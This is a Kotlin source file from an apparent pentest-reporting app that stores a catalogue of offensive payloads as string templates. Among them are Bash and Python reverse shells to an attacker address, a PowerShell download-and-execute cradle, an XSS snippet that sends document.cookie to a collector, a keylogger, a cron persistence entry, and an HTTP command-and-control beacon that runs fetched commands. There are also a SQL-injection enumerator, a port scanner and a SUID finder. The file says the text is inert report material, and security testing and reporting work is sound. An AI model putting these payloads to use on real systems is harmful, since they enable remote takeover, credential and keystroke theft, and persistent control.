package com.erikraft.tool.documents

import com.erikraft.tool.R

/**
 * Reference payload source text used to seed the report editor and the PDF
 * payload report. The text is inert: it is written into a document and never
 * executed or evaluated by the app. Templates are starting points for a
 * pentest report, not a runtime.
 */
data class PayloadTemplate(
    val id: String,
    val name: String,
    val description: String,
    val language: String,
    val payloadTypeRes: Int,
    val code: String,
)

object PayloadTemplates {

    val all: List<PayloadTemplate> = listOf(
        PayloadTemplate(
            id = "ransomware_simulator",
            name = "Ransomware simulator (Python)",
            description = "Renames .txt files to .encrypted. Simulation only: no real encryption.",
            language = "Python",
            payloadTypeRes = R.string.pdf_tools_type_malware_simulation,
            code = """
                import os
                import shutil


                def ransomware_simulator(directory):
                    for filename in os.listdir(directory):
                        if filename.endswith(".txt"):
                            filepath = os.path.join(directory, filename)
                            shutil.move(filepath, filepath + ".encrypted")
                            print("Encriptado:", filename)


                if __name__ == "__main__":
                    ransomware_simulator(".")
            """.trimIndent(),
        ),
        PayloadTemplate(
            id = "reverse_shell_bash",
            name = "Reverse shell (Bash)",
            description = "Bash /dev/tcp reverse shell. Replace the host and port before use.",
            language = "Shell",
            payloadTypeRes = R.string.pdf_tools_type_malware_simulation,
            code = """
                # Replace ATTACKER_IP and PORT with the listener endpoint.
                bash -i >& /dev/tcp/ATTACKER_IP/PORT 0>&1
            """.trimIndent(),
        ),
        PayloadTemplate(
            id = "reverse_shell_python",
            name = "Reverse shell (Python)",
            description = "Socket reverse shell that attaches an interactive /bin/sh.",
            language = "Python",
            payloadTypeRes = R.string.pdf_tools_type_malware_simulation,
            code = """
                import os
                import socket
                import subprocess

                ATTACKER_IP = "10.0.0.5"
                PORT = 4444

                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.connect((ATTACKER_IP, PORT))
                for stream in (0, 1, 2):
                    os.dup2(sock.fileno(), stream)
                subprocess.call(["/bin/sh", "-i"])
            """.trimIndent(),
        ),
        PayloadTemplate(
            id = "powershell_cradle",
            name = "PowerShell download cradle",
            description = "In-memory download and execute cradle using Net.WebClient.",
            language = "PowerShell",
            payloadTypeRes = R.string.pdf_tools_type_malware_simulation,
            code = """
                ${'$'}client = New-Object Net.WebClient
                ${'$'}client.Headers.Add("User-Agent", "Mozilla/5.0")
                IEX ${'$'}client.DownloadString("http://10.0.0.5/payload.ps1")
            """.trimIndent(),
        ),
        PayloadTemplate(
            id = "sqli_union_enum",
            name = "SQLi UNION enumerator (Python)",
            description = "Walks the UNION column count against an authorized target.",
            language = "Python",
            payloadTypeRes = R.string.pdf_tools_type_sqli_xss,
            code = """
                import requests

                TARGET = "http://authorized-target.local/item?id=1"

                for columns in range(1, 8):
                    filler = ",".join("NULL" for _ in range(columns))
                    payload = "1 UNION SELECT " + filler + "-- -"
                    response = requests.get(TARGET + payload, timeout=10)
                    print(columns, response.status_code, len(response.text))
            """.trimIndent(),
        ),
        PayloadTemplate(
            id = "xss_cookie_harvest",
            name = "XSS cookie exfiltration (JavaScript)",
            description = "Beacons the document cookie to a collector. Reflected XSS lab sample.",
            language = "JavaScript",
            payloadTypeRes = R.string.pdf_tools_type_sqli_xss,
            code = """
                new Image().src =
                    "http://10.0.0.5/collect?c=" +
                    encodeURIComponent(document.cookie);
            """.trimIndent(),
        ),
        PayloadTemplate(
            id = "threaded_port_scanner",
            name = "Threaded port scanner (Python)",
            description = "Bounded TCP connect scan over a port range.",
            language = "Python",
            payloadTypeRes = R.string.pdf_tools_type_automation,
            code = """
                import socket
                from concurrent.futures import ThreadPoolExecutor


                def probe(host, port):
                    with socket.socket() as sock:
                        sock.settimeout(0.6)
                        return port if sock.connect_ex((host, port)) == 0 else None


                def scan(host, ports):
                    with ThreadPoolExecutor(max_workers=200) as pool:
                        found = pool.map(lambda port: probe(host, port), ports)
                    return sorted(port for port in found if port)


                if __name__ == "__main__":
                    print(scan("10.0.0.5", range(1, 1025)))
            """.trimIndent(),
        ),
        PayloadTemplate(
            id = "keylogger_reference",
            name = "Keystroke logger (Python)",
            description = "pynput listener that appends key events to a log file.",
            language = "Python",
            payloadTypeRes = R.string.pdf_tools_type_malware_simulation,
            code = """
                from pynput import keyboard

                LOG_PATH = "keys.log"


                def on_press(key):
                    with open(LOG_PATH, "a", encoding="utf-8") as handle:
                        handle.write(str(key) + "\n")


                with keyboard.Listener(on_press=on_press) as listener:
                    listener.join()
            """.trimIndent(),
        ),
        PayloadTemplate(
            id = "cron_persistence",
            name = "Cron persistence (Bash)",
            description = "Installs a five-minute cron entry that survives reboot.",
            language = "Shell",
            payloadTypeRes = R.string.pdf_tools_type_automation,
            code = """
                ( crontab -l 2>/dev/null; \
                  echo "*/5 * * * * /bin/bash ${'$'}HOME/.cache/update.sh" ) | crontab -
            """.trimIndent(),
        ),
        PayloadTemplate(
            id = "http_beacon",
            name = "HTTP beacon (Python)",
            description = "Polls a task endpoint, runs the returned command and posts output.",
            language = "Python",
            payloadTypeRes = R.string.pdf_tools_type_malware_simulation,
            code = """
                import subprocess
                import time

                import requests

                C2_URL = "http://10.0.0.5:8080"
                INTERVAL = 30


                def beacon():
                    while True:
                        task = requests.get(C2_URL + "/task", timeout=10).text
                        output = subprocess.run(
                            task, shell=True, capture_output=True, text=True
                        ).stdout
                        requests.post(C2_URL + "/result", data=output)
                        time.sleep(INTERVAL)


                if __name__ == "__main__":
                    beacon()
            """.trimIndent(),
        ),
        PayloadTemplate(
            id = "suid_enumerator",
            name = "SUID enumerator (Bash)",
            description = "Lists setuid binaries for local privilege-escalation review.",
            language = "Shell",
            payloadTypeRes = R.string.pdf_tools_type_automation,
            code = """
                find / -perm -4000 -type f 2>/dev/null | while read -r binary; do
                    ls -l "${'$'}binary"
                done
            """.trimIndent(),
        ),
    )

    fun byId(id: String?): PayloadTemplate? = all.firstOrNull { it.id == id }
}
